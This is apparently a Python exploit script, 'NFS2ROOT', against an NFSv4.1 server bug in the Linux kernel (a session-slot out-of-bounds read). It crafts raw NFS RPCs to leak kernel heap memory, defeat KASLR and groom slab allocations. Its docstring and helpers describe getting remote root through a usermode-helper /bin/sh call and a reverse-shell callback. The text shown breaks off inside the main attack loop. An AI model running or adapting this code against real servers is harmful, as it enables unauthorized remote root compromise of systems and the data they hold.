#!/usr/bin/env python3
"""NFS2ROOT - CVE-2026-99362 (nfsd4_session slot OOB), NFSv4.1 over TCP only.

Usage:  nfs2root_final.py <host> [port]

Everything happens over the NFS connection: the exploit leaks the nfsd heap,
rebuilds the KASLR slide from the leaked page, frees a kmalloc-64 conn, rewrites
it with the usermode-helper request, and triggers it by closing the socket.
The proof is read back over NFS. No SSH, no local file, no hard-coded target.
"""
import os, socket, struct, sys, time, collections

CACHED, NSLOTS, DATALEN = 100, 84, 3840
GROUP_INFO = 0xfffffe0000000008          # fixed cpu_entry_area group_info
POISON1, POISON2 = 0xdead000000000100, 0xdead000000000122
HLO, HHI = 0xffff800000000000, 0xffffc90000000000
MODLO, MODHI = 0xffffffffc0000000, 0xfffffffff0000000
KTEXT, KBASE_RANGE, KSTEP = 0xffffffff81000000, 0x40000000, 0x200000

# _text-relative offsets of pointers that show up in leaked nfsd pages
ANCHORS = (0x1262c0, 0x17d0e40, 0x17d8cc0, 0x1802b20,          # it_real_fn, kbd_handler, class_dir_ktype, input_class
           0x350c0, 0x35180, 0x39740, 0xe3a000, 0xe445c0, 0xe44ee0,
           0xe45700, 0xe457c0, 0xe458e0, 0xe46580, 0xe46fc0, 0xe48fa0,
           0x16521e0, 0x16526e8)
CUMH_OFF, SH_OFF = 0x9cdc0, 0x10753d1     # call_usermodehelper_exec_work, "/bin/sh"

OP_OPEN, OP_PUTROOTFH, OP_LOOKUP, OP_GETFH, OP_PUTFH = 18, 24, 15, 10, 22
OP_DESTROY, OP_CLOSE, OP_READ, OP_SEQUENCE = 44, 39, 25, 53
OP_WRITE = 38
OP_EXCHANGE_ID, OP_CREATE_SESSION = 42, 43
AUTH_NULL, AUTH_UNIX = 0, 1
EXPORT = (b"srv", b"nfs", b"shared")
PROOF = b"r"


def p32(x): return struct.pack(">I", x & 0xFFFFFFFF)
def p64(x): return struct.pack(">Q", x)
def pad4(n): return (4 - n % 4) % 4
def opaque(b): return p32(len(b)) + b + b"\x00" * pad4(len(b))
def u32(b, o): return struct.unpack_from(">I", b, o)[0]


CRED = [None]   # optional (uid, [gids], machine-name) override for AUTH_UNIX

def rpc(xid, body, flavor):
    if flavor == AUTH_NULL:
        cred = p32(AUTH_NULL) + p32(0)
    else:
        if CRED[0] is not None:
            uid, gids, name = CRED[0]
            gh = b"".join(p32(g) for g in gids)
            cb = p32(0) + opaque(name) + p32(uid) + p32(0) + p32(len(gids)) + gh
        else:
            cb = p32(0) + opaque(b"x") + p32(0) + p32(0) + p32(0)
        cred = p32(AUTH_UNIX) + p32(len(cb)) + cb
    return (p32(xid) + p32(0) + p32(2) + p32(100003) + p32(4) + p32(1)
            + cred + p32(0) + p32(0) + body)


def compound(tag, ops):
    return opaque(tag) + p32(1) + p32(len(ops)) + b"".join(ops)


def chan(cached, slots):
    return (p32(0) + p32(1048576) + p32(1048576) + p32(cached)
            + p32(16) + p32(slots) + p32(0))


def create_session(clid, seq, cached, slots):
    return (p32(OP_CREATE_SESSION) + p64(clid) + p32(seq) + p32(0)
            + chan(cached, slots) + chan(0, 1) + p32(0) + p32(1) + p32(0))


def sequence(sid, seqid, cachethis, slot):
    return p32(OP_SEQUENCE) + sid + p32(seqid) + p32(slot) + p32(0) + p32(cachethis)


def open_fh(clid, owner):
    return (p32(OP_OPEN) + p32(0) + p32(1) + p32(0) + p64(clid)
            + opaque(owner) + p32(0) + p32(4))


def read_file(host, port, path, timeout=15.0, cached=CACHED):
    """Read one server-side file back over a fresh NFSv4.1 client.

    `path` is server-absolute, e.g. b"/srv/nfs/shared/p".  Used by the
    endgame when the attacker is not on the server (host-side run behind a
    port-forward): the proof file lives on the server, not in the attacker's
    mount namespace.
    """
    if isinstance(path, str):
        path = path.encode()
    comps = [c for c in path.split(b"/") if c]
    nf = NFS(host, port)
    nf.s.settimeout(timeout)
    try:
        def putfh(f): return p32(OP_PUTFH) + opaque(f)
        r = nf.call(compound(b"", [
            p32(OP_EXCHANGE_ID) + p64(int.from_bytes(os.urandom(8), "big"))
            + opaque(b"rd-" + os.urandom(4).hex().encode())
            + p32(0) + p32(0) + p32(0)]))
        st, ops = walk(r)
        if not ops or ops[0][1] != 0:
            raise RuntimeError("EXCHANGE_ID: %s %s" % (st, ops))
        clid = struct.unpack_from(">Q", r, ops[0][2])[0]
        r = nf.call(compound(b"", [create_session(clid, 1, cached, 4)]))
        st, ops = walk(r)
        if not ops or ops[0][1] != 0:
            raise RuntimeError("CREATE_SESSION: %s %s" % (st, ops))
        carrier = r[ops[0][2]:ops[0][2] + 16]
        nf.call(compound(b"", [sequence(carrier, 1, 0, 0), p32(58) + p32(0)]))
        r = nf.call(compound(b"R", [sequence(carrier, 2, 0, 0),
                                    p32(OP_PUTROOTFH)]
                             + [p32(OP_LOOKUP) + opaque(c) for c in comps]
                             + [p32(OP_GETFH)]), AUTH_UNIX)
        st, ops = walk(r)
        fh = next((r[o + 4:o + 4 + u32(r, o)] for n, s, o in ops
                   if n == OP_GETFH and not s), None)
        if not fh:
            raise RuntimeError("lookup %r: %s %s"
                               % (b"/".join(comps), st, ops))
        r = nf.call(compound(b"O", [sequence(carrier, 3, 0, 0), putfh(fh),
                                    open_fh(clid, b"reader")]), AUTH_UNIX)
        st, ops = walk(r)
        stateid = next((r[o:o + 16] for n, s, o in ops if n == OP_OPEN and not s), None)
        if not stateid:
            raise RuntimeError("OPEN: %s %s" % (st, ops))
        out, seqid, off = b"", 4, 0
        while True:
            # READ uses the CURRENT filehandle, which does not persist across
            # COMPOUNDs: re-select it in every READ request.
            r = nf.call(compound(b"RD", [sequence(carrier, seqid, 0, 0),
                                         putfh(fh),
                                         p32(OP_READ) + stateid + p64(off)
                                         + p32(4096)]), AUTH_UNIX)
            seqid += 1
            st, ops = walk(r)
            data, eof = b"", False
            for n, s, o in ops:
                if n == OP_READ and s:
                    raise RuntimeError("READ: %s %s" % (st, ops))
                if n == OP_READ and not s:
                    eof = bool(u32(r, o))
                    ln = u32(r, o + 4)
                    data = r[o + 8:o + 8 + ln]
            if not data:
                break
            out += data
            off += len(data)
            if eof or len(out) > (1 << 20):
                break
        return out
    finally:
        try:
            nf.s.close()
        except Exception:
            pass


def write_file(host, port, path, data, timeout=15.0, cached=CACHED):
    """Create/overwrite one server-side file through the NFS export.

    Used by the endgame to hand the reverse-shell callback address to the
    helper without any root access on the attacker side: the export is
    usually writable, and the helper reads the file from its own namespace.
    """
    if isinstance(path, str):
        path = path.encode()
    comps = [c for c in path.split(b"/") if c]
    if not comps:
        raise ValueError("empty path")
    name, parent = comps[-1], comps[:-1]
    nf = NFS(host, port)
    nf.s.settimeout(timeout)
    try:
        def putfh(f): return p32(OP_PUTFH) + opaque(f)

        def lookup_dir():
            r = nf.call(compound(b"R", [sequence(carrier, 2, 0, 0),
                                        p32(OP_PUTROOTFH)]
                                 + [p32(OP_LOOKUP) + opaque(c) for c in parent]
                                 + [p32(OP_GETFH)]), AUTH_UNIX)
            st, ops = walk(r)
            if st:
                raise RuntimeError("lookup dir %r: %s" % (b"/".join(parent), st))
            fh = next((r[o + 4:o + 4 + u32(r, o)] for n, s, o in ops
                       if n == OP_GETFH and not s), None)
            if not fh:
                raise RuntimeError("no directory fh for %r" % (b"/".join(parent),))
            return fh

        r = nf.call(compound(b"", [
            p32(OP_EXCHANGE_ID) + p64(int.from_bytes(os.urandom(8), "big"))
            + opaque(b"wr-" + os.urandom(4).hex().encode())
            + p32(0) + p32(0) + p32(0)]))
        st, ops = walk(r)
        if not ops or ops[0][1] != 0:
            raise RuntimeError("EXCHANGE_ID: %s %s" % (st, ops))
        clid = struct.unpack_from(">Q", r, ops[0][2])[0]
        r = nf.call(compound(b"", [create_session(clid, 1, cached, 4)]))
        st, ops = walk(r)
        if not ops or ops[0][1] != 0:
            raise RuntimeError("CREATE_SESSION: %s %s" % (st, ops))
        carrier = r[ops[0][2]:ops[0][2] + 16]
        nf.call(compound(b"", [sequence(carrier, 1, 0, 0), p32(58) + p32(0)]))
        dirfh = lookup_dir()

        # OPEN(CREATE, UNCHECKED, empty attrs, CLAIM_NULL name), then GETFH
        # OPEN4_CREATE / UNCHECKED / fattr4 = bitmap(2 words: MODE) +
        # attrlist(MODE=0644) / CLAIM_NULL + name.  A fattr4 needs BOTH the
        # bitmap and the attrlist length, even when the bitmap is empty.
        create = (p32(OP_OPEN) + p32(0) + p32(2) + p32(0) + p64(clid)
                  + opaque(b"writer")
                  + p32(1)                            # OPEN4_CREATE
                  + p32(0)                            # UNCHECKED
                  + p32(2) + p32(0) + p32(2)          # bitmap: word1 = MODE
                  + p32(4) + p32(0o755)               # attrlist: mode
                  + p32(0) + opaque(name))            # CLAIM_NULL + name
        r = nf.call(compound(b"O", [sequence(carrier, 3, 0, 0), putfh(dirfh),
                                    create, p32(OP_GETFH)]), AUTH_UNIX)
        st, ops = walk(r)
        stateid = next((r[o:o + 16] for n, s, o in ops
                        if n == OP_OPEN and not s), None)
        fh = next((r[o + 4:o + 4 + u32(r, o)] for n, s, o in ops
                   if n == OP_GETFH and not s), None)
        if not stateid or not fh:
            raise RuntimeError("OPEN(CREATE) %r: %s %s"
                               % (name, st, ops))

        # WRITE(FILE_SYNC), then CLOSE
        payload = data if isinstance(data, bytes) else data.encode()
        r = nf.call(compound(b"W", [sequence(carrier, 4, 0, 0), putfh(fh),
                                    p32(OP_WRITE) + stateid + p64(0) + p32(2)
                                    + p32(len(payload)) + payload
                                    + b"\x00" * pad4(len(payload))]), AUTH_UNIX)
        st, ops = walk(r)
        wr = next(((s, o) for n, s, o in ops if n == OP_WRITE), None)
        if wr is None or wr[0]:
            raise RuntimeError("WRITE %r: %s %s" % (name, st, ops))
        nf.call(compound(b"C", [sequence(carrier, 5, 0, 0), putfh(fh),
                                p32(OP_CLOSE) + stateid]), AUTH_UNIX)
        return len(payload)
    finally:
        try:
            nf.s.close()
        except Exception:
            pass


class NFS:
    def __init__(self, host, port):
        self.s = socket.create_connection((host, port), timeout=10)
        self.s.settimeout(25)
        self.xid = 0x70000000 + (os.getpid() & 0xfff)

    def call(self, body, flavor=AUTH_NULL):
        self.xid += 1
        msg = rpc(self.xid, body, flavor)
        self.s.sendall(p32(0x80000000 | len(msg)) + msg)
        return self.recv()

    def recv(self):
        data, last = b"", False
        while not last:
            h = self.s.recv(4)
            if len(h) < 4: return None
            n = struct.unpack(">I", h)[0]; last = bool(n & 0x80000000)
            n &= 0x7FFFFFFF; chunk = b""
            while len(chunk) < n:
                part = self.s.recv(n - len(chunk))
                if not part: return None
                chunk += part
            data += chunk
        if len(data) < 24 or data[4:8] != p32(1) or data[8:12] != p32(0):
            return None
        off = 20 + ((struct.unpack(">I", data[16:20])[0] + 3) // 4) * 4
        if off + 4 > len(data):
            if os.environ.get("NFS2ROOT_DEBUG") == "1":
                print("[dbg] recv short body off=%d len=%d" % (off, len(data)),
                      flush=True)
            return None
        if u32(data, off) != 0:
            if os.environ.get("NFS2ROOT_DEBUG") == "1":
                print("[dbg] recv nfs status=%d len=%d"
                      % (u32(data, off), len(data)), flush=True)
            return None
        return data[off + 4:]


def walk(r):
    """COMPOUND4res -> (status, [(opnum, op_status, result_offset), ...])."""
    if not r or len(r) < 12: return None, []
    st = u32(r, 0); off = 4
    tl = u32(r, off); off += 4 + tl + pad4(tl)
    n = u32(r, off); off += 4; ops = []
    for _ in range(n):
        if off + 8 > len(r): break
        opn, ost = u32(r, off), u32(r, off + 4); off += 8
        ops.append((opn, ost, off))
        if ost: break
        if opn == OP_SEQUENCE: off += 36
        elif opn in (OP_PUTROOTFH, OP_PUTFH, OP_DESTROY, OP_CLOSE):
            if opn == OP_PUTFH: off += 0
        elif opn == OP_LOOKUP: pass
        elif opn == OP_GETFH:
            l = u32(r, off); off += 4 + l + pad4(l)
        elif opn == OP_READ:
            l = u32(r, off + 4); off += 8 + l + pad4(l)
        elif opn == OP_CREATE_SESSION:
            off += 16 + 8 + 56
        elif opn == OP_OPEN:
            # stateid(16) + change_info4(atomic+2x8) + rflags(4) +
            # attrset bitmap + delegation
            off += 16 + 20 + 4
            l = u32(r, off)
            off += 4 + l * 4
            dt = u32(r, off)
            off += 4
            if dt in (1, 2):
                off += 16 + 4          # delegation stateid + recall
        elif opn == OP_WRITE:
            off += 16                  # count + committed + verifier
        else:
            break
    return st, ops


def corrupt_tag(datalen):
    t = bytearray(64)
    struct.pack_into("<I", t, 1, 0xFFFFFFFF)
    struct.pack_into("<I", t, 5, 0xFFFFFFFF)
    struct.pack_into("<Q", t, 9, GROUP_INFO)
    struct.pack_into("<I", t, 57, datalen)
    struct.pack_into("<H", t, 61, 1)
    t[63] = 0x02 | 0x04 | 0x08
    return bytes(t)


def short_tag(group_info):
    t = bytearray(42); t[0] = 0xFA
    struct.pack_into("<I", t, 1, 0xFFFFFFFF)
    struct.pack_into("<I", t, 5, 0xFFFFFFFF)
    struct.pack_into("<Q", t, 9, group_info)
    return bytes(t)


SEEN = set()      # (sessionid, slotid) already leaked; keeps a j0 sweep moving


def leak_once(nf, sid, j0, seq1, seq2, debug=False):
    nf.call(compound(corrupt_tag(DATALEN), [sequence(sid, seq1, 1, j0)]))
    r2 = nf.call(compound(short_tag(GROUP_INFO), [sequence(sid, seq2, 1, j0)]))
    st2 = walk(r2)[0]
    if st2 is None: return None
    _sc = os.environ.get("NFS2ROOT_SCANSEQ")
    if _sc is not None:
        sc = int(_sc, 0)
    else:
        # Legacy heuristic: the truncated second reply's status bytes encode
        # the seqid the corrupted neighbour carries.
        sc = ((st2 >> 16) & 0xFF) | (((st2 >> 8) & 0xFF) << 8) | ((st2 & 0xFF) << 16) \
             | (((len(short_tag(GROUP_INFO)) >> 24) & 0xFF) << 24)
    if debug:
        print("[dbg] j0=%d st2=%#x sc=%#x" % (j0, st2, sc), flush=True)
    for j in range(NSLOTS):
        if j == j0 or (sid, j) in SEEN: continue
        rr = nf.call(compound(b"", [sequence(sid, sc, 1, j)]))
        if rr and len(rr) >= DATALEN + 8:
            if debug:
                print("[dbg] j0=%d corrupted slot=%d blob=%d st2=%#x sc=%#x"
                      % (j0, j, len(rr), st2, sc), flush=True)
            SEEN.add((sid, j))
            return sc, rr[-DATALEN:]
    return None


def scan_conns(blob):
    out = []
    for o in range(0, len(blob) - 0x40):
        cb = struct.unpack_from("<Q", blob, o + 0x28)[0]
        if not (MODLO <= cb < MODHI): continue
        xp = struct.unpack_from("<Q", blob, o + 0x10)[0]
        se = struct.unpack_from("<Q", blob, o + 0x30)[0]
        if not (HLO <= xp < HHI and HLO <= se < HHI): continue
        if blob[o + 0x38] > 3: continue
        out.append(dict(o=o, xp=xp, ses=se,
                        nx=struct.unpack_from("<Q", blob, o + 0x18)[0],
                        pr=struct.unpack_from("<Q", blob, o + 0x20)[0],
                        q0=struct.unpack_from("<Q", blob, o)[0],
                        q8=struct.unpack_from("<Q", blob, o + 8)[0]))
    return out


def vote_conn_base(conns):
    v = collections.Counter()
    for c in conns:
        if c['q0'] == POISON1 and c['q8'] == POISON2:      # freed: self-ptr
            own = c['nx'] - 0x18
            if HLO <= own < HHI: v[own - c['o']] += 1
    for a in conns:                                        # live cross-links
        for link in (a['nx'], a['pr']):
            t = link - 0x18
            if not (HLO <= t < HHI): continue
            for b in conns: v[t - b['o']] += 1
    if not v: return None
    base, n = v.most_common(1)[0]
    return base if n >= 2 else None


def vote_slide(blob):
    # the leak window starts at slot->sl_data (slot+0x47): objects are at odd
    # offsets, so pointers must be scanned at every byte offset.
    v = collections.Counter()
    for o in range(0, len(blob) - 8):
        q = struct.unpack_from("<Q", blob, o)[0]
        if not (KTEXT <= q < KTEXT + KBASE_RANGE): continue
        for a in ANCHORS:
            s = q - KTEXT - a
            if 0 <= s < KBASE_RANGE and s % KSTEP == 0: v[s] += 1
    if not v: return None
    s, n = v.most_common(1)[0]
    return s if n >= 2 else None


def main():
    if len(sys.argv) < 2:
        print(__doc__.strip()); return 2
    try:
        import resource
        resource.setrlimit(resource.RLIMIT_NOFILE, (65535, 65535))
    except Exception:
        pass
    global DATALEN
    host = sys.argv[1]
    port = int(sys.argv[2]) if len(sys.argv) > 2 else 2049
    # The forged sl_datalen decides how far past the slot array the replay
    # reads.  The 84-slot array is one order-1 block (8192 bytes); the default
    # 3840 never crosses it, so it can only ever show other nfsd4_slot records.
    # Raise it to reach the following physical pages (kmalloc-64 conn slabs).
    DATALEN = int(os.environ.get("NFS2ROOT_DATALEN", str(DATALEN)), 0)
    nf = NFS(host, port)
    call = nf.call

    # ---- client, carrier, export file handles
    owner = b"nfs2root-" + os.urandom(8).hex().encode()
    r = call(compound(b"", [p32(OP_EXCHANGE_ID) + p64(int.from_bytes(os.urandom(8), "big"))
                            + opaque(owner) + p32(0) + p32(0) + p32(0)]))
    st, ops = walk(r)
    if not ops or ops[0][1]: print("[!] EXCHANGE_ID failed"); return 1
    clid = struct.unpack_from(">Q", r, ops[0][2])[0]
    carrier = None
    r = call(compound(b"", [create_session(clid, 1, CACHED, 4)]))
    st, ops = walk(r)
    if not ops or ops[0][1]: print("[!] CREATE_SESSION failed"); return 1
    carrier = r[ops[0][2]:ops[0][2] + 16]
    csq = [1]
    def nextcs():
        csq[0] += 1; return csq[0]
    seqn = [0]
    def nextseq():
        seqn[0] += 1; return seqn[0]
    call(compound(b"", [sequence(carrier, nextseq(), 0, 0), p32(58) + p32(0)]))

    def lookup(n): return p32(OP_LOOKUP) + opaque(n)
    r = call(compound(b"G", [sequence(carrier, nextseq(), 0, 0), p32(OP_PUTROOTFH)]
                      + [lookup(x) for x in EXPORT] + [p32(OP_GETFH)]), AUTH_UNIX)
    st, ops = walk(r)
    dirfh = next((r[o + 4:o + 4 + u32(r, o)] for n, s, o in ops if n == OP_GETFH and not s), None)
    if not dirfh: print("[!] export dir not found"); return 1

    # any regular file of the export gives the FH used as OPEN/PUTFH target
    fh = None
    for name in (b"LISEZMOI.txt", PROOF):
        r = call(compound(b"F", [sequence(carrier, nextseq(), 0, 0), p32(OP_PUTFH) + opaque(dirfh),
                                  lookup(name), p32(OP_GETFH)]), AUTH_UNIX)
        st, ops = walk(r)
        fh = next((r[o + 4:o + 4 + u32(r, o)] for n, s, o in ops if n == OP_GETFH and not s), None)
        if fh: break
    if not fh: print("[!] no file handle in export"); return 1
    # ---- wait for the v4 grace period
    for _ in range(40):
        nm = bytearray(64); struct.pack_into("<I", nm, 0x38, 0x47000000)
        st, _ = walk(call(compound(b"g", [sequence(carrier, nextseq(), 0, 0),
                                          p32(OP_PUTFH) + opaque(fh),
                                          open_fh(clid, bytes(nm))]), AUTH_UNIX))
        if st != 10013: break
        time.sleep(5)

    print("[*] client %016x carrier %s" % (clid, carrier.hex()), flush=True)

    # ---- calibration mode (research): drive kmalloc-96 and kmalloc-64 to an
    # exact slab boundary using /sys/kernel/slab/*/slabs, then create the
    # victim as a *solo* CREATE_SESSION so its conn allocation is the very next
    # kmalloc-64 allocation: it starts a fresh conn page right after the
    # victim's two slot pages.  Run with a single vCPU and one nfsd thread.
    # ---- kmalloc-192 session leak: choose maxresp_cached=192 so slot_bytes =
    # (192-80)+72 = 184 and a 2-slot session struct is 176+16 = 192: slots and
    # nfsd4_session share kmalloc-192.  The OOB slot then leaks session objects;
    # se_sessionid (+56) identifies them and se_conns.next (+152) is a conn
    # address (cn_persession is at conn+0).  Tag layout for slotsize 184:
    # tag[i] lands at neighbour+(i-81), tag_len = maxresp_cached-36 = 156.
    leak192 = int(os.environ.get("NFS2ROOT_LEAK192", "0"))
    if leak192:
        S192, TAG192 = 160, 124

        def tag192(datalen, seqid, group_info):
            t = bytearray(TAG192)
            struct.pack_into("<I", t, 49, seqid & 0xFFFFFFFF)   # sl_seqid
            struct.pack_into("<I", t, 53, 0)                    # sl_status
            struct.pack_into("<I", t, 57, 0xFFFFFFFF)           # cr_uid
            struct.pack_into("<I", t, 61, 0xFFFFFFFF)           # cr_gid
            struct.pack_into("<Q", t, 65, group_info)           # cr_group_info
            struct.pack_into("<I", t, 113, datalen)             # sl_datalen
            struct.pack_into("<H", t, 117, 1)                   # sl_opcnt
            t[119] = 0x02 | 0x04 | 0x08                         # sl_flags
            return bytes(t)

        sids = []
        for _ in range(leak192):
            r = call(compound(b"", [create_session(clid, nextcs(), S192, 2)]))
            st, o = walk(r)
            if not o or o[0][1]:
                print("[!] leak192 create failed (%s)" % st, flush=True)
                break
            sids.append(r[o[0][2]:o[0][2] + 16])
            if len(sids) == 1:
                print("[dbg] granted maxresp_cached=%d maxreqs=%d"
                      % (u32(r, o[0][2] + 36), u32(r, o[0][2] + 44)),
                      flush=True)
        print("[*] leak192: %d sessions (cached=%d, maxreqs=2, slotsize=152)"
              % (len(sids), S192), flush=True)
        known = set(sids)
        dump = os.environ.get("NFS2ROOT_DUMP")
        # trigger a few sessions per round, then scan all our slots once
        for rnd in range(0, min(len(sids), 32), 4):
            sq = 0x5a5a0000 + rnd
            for at in range(rnd, rnd + 4):
                if at >= len(sids): break
                sid = sids[at]
                for s in (0, 1):
                    rp = call(compound(b"", [sequence(sid, 1, 1, s)]), AUTH_UNIX)
                    if rnd == 0 and at == 0:
                        print("[dbg] prime slot%d len=%s walk=%s"
                              % (s, len(rp) if rp else None, walk(rp)), flush=True)
                tr = call(compound(tag192(DATALEN, sq, GROUP_INFO),
                                   [sequence(sid, 2, 1, 0)]))
                if rnd == 0 and at == 0:
                    print("[dbg] trigger reply len=%s walk=%s"
                          % (len(tr) if tr else None, walk(tr)), flush=True)
                    rr2 = call(compound(b"", [sequence(sid, 2, 1, 0)]))
                    print("[dbg] self-replay len=%s walk=%s"
                          % (len(rr2) if rr2 else None, walk(rr2)), flush=True)
                    if rr2:
                        pat = struct.pack("<I", sq)
                        oo = rr2.find(pat)
                        print("[dbg] sq@%s tail=%s" % (oo, rr2[-64:].hex()),
                              flush=True)
            blob = None
            for sid_i in sids:
                for s in (0, 1):
                    rr = call(compound(b"", [sequence(sid_i, sq, 1, s)]))
                    if rr and len(rr) >= DATALEN + 8:
                        blob = rr[-DATALEN:]; break
                if blob: break
            if not blob:
                print("[dbg] leak192 round %d: no blob" % rnd, flush=True)
                continue
            if dump:
                with open("%s.l192.r%02d" % (dump, rnd), "wb") as fh:
                    fh.write(blob)
            hits = []
            for o in range(0, len(blob) - 16 + 1):
                if blob[o:o + 16] in known:
                    conn = struct.unpack_from("<Q", blob, o + 96)[0]
                    sl0 = struct.unpack_from("<Q", blob, o + 120)[0]
                    hits.append((o, blob[o:o + 16], conn, sl0))
            print("[dbg] leak192 round %d: blob=%d sessionid_hits=%d"
                  % (rnd, len(blob), len(hits)), flush=True)
            for o, sidv, conn, sl0 in hits[:6]:
                print("[+] sid@%#x %s se_conns.next=%#x se_slots[0]=%#x"
                      % (o, sidv.hex(), conn, sl0), flush=True)
            if hits:
                return 0
        print("[!] leak192: no session object in %d triggers" % min(len(sids), 32),
              flush=True)
        return 3

    if os.environ.get("NFS2ROOT_CALIBRATE") == "1":
        def objs_per(name):
            with open("/sys/kernel/slab/%s/objs_per_slab" % name) as fh:
                return int(fh.read().split()[0])

        OPS = objs_per("kmalloc-96")   # 42 for slot_bytes=92, order 0
        OP64 = objs_per("kmalloc-64")  # 64, order 0

        def slabs(name):
            try:
                with open("/sys/kernel/slab/%s/slabs" % name) as fh:
                    return int(fh.read().split()[0])
            except Exception as e:
                print("[!] cannot read %s slabs: %r" % (name, e), flush=True)
                return -1

        def calib_session():
            r = call(compound(b"", [create_session(clid, nextcs(), CACHED, 1)]))
            st, o = walk(r)
            if not o or o[0][1]:
                print("[!] calibration CREATE_SESSION failed (%s)" % st, flush=True)
                return False
            return True

        # 0) Drain the kmalloc-64 free pool (left by closed connections and
        # expired clients) with live conn-only transports, so the victim loop
        # reaches a slab boundary quickly.  Safe with 1 vCPU even with many
        # nfsd threads: all allocations stay on CPU0.
        drain = int(os.environ.get("NFS2ROOT_DRAIN", "0"))
        drain_socks = []
        for _ in range(drain):
            try:
                s = NFS(host, port)
                r = s.call(compound(b"", [sequence(carrier, nextseq(), 0, 0)]))
                st, o = walk(r)
                if not (st == 0 and o and not o[0][1]):
                    print("[!] drain conn failed (%s)" % st, flush=True)
                    s.close(); break
                drain_socks.append(s)
            except Exception as e:
                print("[!] drain stopped: %r" % (e,), flush=True); break
        if drain:
            print("[*] calibration: drained %d live conns" % len(drain_socks),
                  flush=True)

        # 1) kmalloc-96: find the next fresh page, then fill it exactly.
        prev = slabs("kmalloc-96")
        if prev < 0: return 1
        found = False
        for _ in range(OPS * 4):
            if not calib_session(): return 1
            cur = slabs("kmalloc-96")
            if cur > prev:
                found = True
                break
            prev = cur
        if not found:
            print("[!] kmalloc-96: no new slab observed", flush=True); return 1
        for _ in range(OPS - 1):
            if not calib_session(): return 1
        s96_full = slabs("kmalloc-96")
        print("[*] calibration: kmalloc-96 page full (objs_per_slab=%d, slabs=%d)"
              % (OPS, s96_full), flush=True)

        # 3) victim loop: each solo 84-slot session starts and ends exactly on a
        # kmalloc-96 page boundary (84 = 2 * objs_per_slab), so its two slot
        # pages are fresh and full.  The victim whose conn allocation hits a
        # kmalloc-64 slab boundary (d64 == 1) gets a fresh conn page right
        # after its second slot page; test the leak on that one.
        tested = 0
        for k in range(260):
            b96, b64 = slabs("kmalloc-96"), slabs("kmalloc-64")
            r = call(compound(b"", [create_session(clid, nextcs(), CACHED, NSLOTS)]))
            st, o = walk(r)
            if not o or o[0][1]:
                print("[!] victim CREATE_SESSION failed (%s)" % st, flush=True)
                return 1
            vsid = r[o[0][2]:o[0][2] + 16]
            vmax = u32(r, o[0][2] + 44)
            a96, a64 = slabs("kmalloc-96"), slabs("kmalloc-64")
            d96, d64 = a96 - b96, a64 - b64
            print("[dbg] victim #%d %s maxreqs=%d d96=%d d64=%d"
                  % (k, vsid.hex(), vmax, d96, d64), flush=True)
            if vmax != NSLOTS:
                print("[!] victim maxreqs=%d (DRC memory?); abort" % vmax, flush=True)
                return 4
            if d64 != 1:
                continue
            tested += 1
            # Prime every slot so the blob shows real slot records and the page
            # boundary is visible.  AUTH_UNIX with 0 gids -> groups_alloc(0) is
            # kmalloc-8, so this does not perturb the kmalloc-64 conn page.
            for i in range(NSLOTS):
                call(compound(b"", [sequence(vsid, 1, 1, i)]), AUTH_UNIX)
            for j0 in range(4, NSLOTS, 4):
                call(compound(b"", [sequence(vsid, 1, 1, j0)]), AUTH_UNIX)
                got = leak_once(nf, vsid, j0, 2, 3, True)
                if not got:
                    continue
                _sc, b0 = got
                cs = scan_conns(b0); sl = vote_slide(b0)
                print("[dbg] calib victim #%d j0=%d blob=%d conns=%d slide=%s"
                      % (k, j0, len(b0), len(cs),
                         hex(sl) if sl else None), flush=True)
                dump = os.environ.get("NFS2ROOT_DUMP")
                if dump:
                    with open("%s.cal.v%03d.j%02d" % (dump, k, j0), "wb") as fh:
                        fh.write(b0)
                if cs:
                    base = vote_conn_base(cs)
                    print("[+] CONN PAGE: victim #%d sid=%s j0=%d base=%s"
                          % (k, vsid.hex(), j0, hex(base) if base else None),
                          flush=True)
                    return 0
        print("[!] calibration: %d aligned victim(s), no conn page leaked"
              % tested, flush=True)
        return 3

    # ---- experimental: batch of victim sessions with no extra allocations
    # between a session's 84 slots and its own conn.  The session whose conn
    # allocation lands on a kmalloc-64 slab boundary starts a fresh conn page
    # right after its slot pages; leak_once() then finds it.
    batch = int(os.environ.get("NFS2ROOT_BATCH", "0"))
    if batch:
        sids = []
        for i in range(0, batch, 14):
            n = min(14, batch - i)
            ops = [sequence(carrier, nextseq(), 0, 0)]
            ops += [create_session(clid, nextcs(), CACHED, NSLOTS) for _ in range(n)]
            r = call(compound(b"", ops)); st, o = walk(r)
            got = [r[x[2]:x[2] + 16] for x in o
                   if x[0] == OP_CREATE_SESSION and not x[1]]
            if len(got) != n:
                print("[!] batch create %d/%d (%s)" % (len(got), n, st), flush=True)
                break
            sids += got
        print("[*] batch: %d sessions x %d slots" % (len(sids), NSLOTS), flush=True)
        _dbg = os.environ.get("NFS2ROOT_DEBUG") == "1"
        if "NFS2ROOT_J0" in os.environ:
            j0s = tuple(int(x, 0) for x in os.environ["NFS2ROOT_J0"].split(",") if x)
        else:
            j0s = (45, 52, 59, 66, 73, 80)
        for idx, sid in enumerate(sids):
            for j0 in j0s:
                call(compound(b"", [sequence(sid, 1, 1, j0)]), AUTH_UNIX)
                got = leak_once(nf, sid, j0, 2, 3, _dbg)
                if not got:
                    continue
                _sc, b0 = got
                cs = scan_conns(b0); sl = vote_slide(b0)
                print("[dbg] batch %d j0=%d blob=%d conns=%d slide=%s"
                      % (idx, j0, len(b0), len(cs),
                         hex(sl) if sl else None), flush=True)
                dump = os.environ.get("NFS2ROOT_DUMP")
                if dump:
                    with open("%s.b%03d.j%02d" % (dump, idx, j0), "wb") as fh:
                        fh.write(b0)
                if cs:
                    base = vote_conn_base(cs)
                    print("[+] conn page: session #%d j0=%d base=%s"
                          % (idx, j0, hex(base) if base else None), flush=True)
                    return 0
        print("[!] batch: no conn page in %d sessions" % len(sids), flush=True)
        return 3


    # ---- leak loop: slide + conn run
    slide = None; pos_sids = []; found = None; j0_hit = None
    attempts = int(os.environ.get("NFS2ROOT_ATTEMPTS", "24"))
    debug = os.environ.get("NFS2ROOT_DEBUG") == "1"
    victim_first = os.environ.get("NFS2ROOT_VICTIM_FIRST") == "1"
    conns_after = int(os.environ.get("NFS2ROOT_CONNS_AFTER", "0"))
    j0_list = tuple(int(x, 0) for x in os.environ.get("NFS2ROOT_J0", "41,42").split(",") if x)
    scan_mode = os.environ.get("NFS2ROOT_SCAN") == "1"
    rotate = os.environ.get("NFS2ROOT_J0_ROTATE") == "1"
    warm_conns = int(os.environ.get("NFS2ROOT_WARM_CONNS", "0"))
    keep_socks = []
    for at in range(attempts):
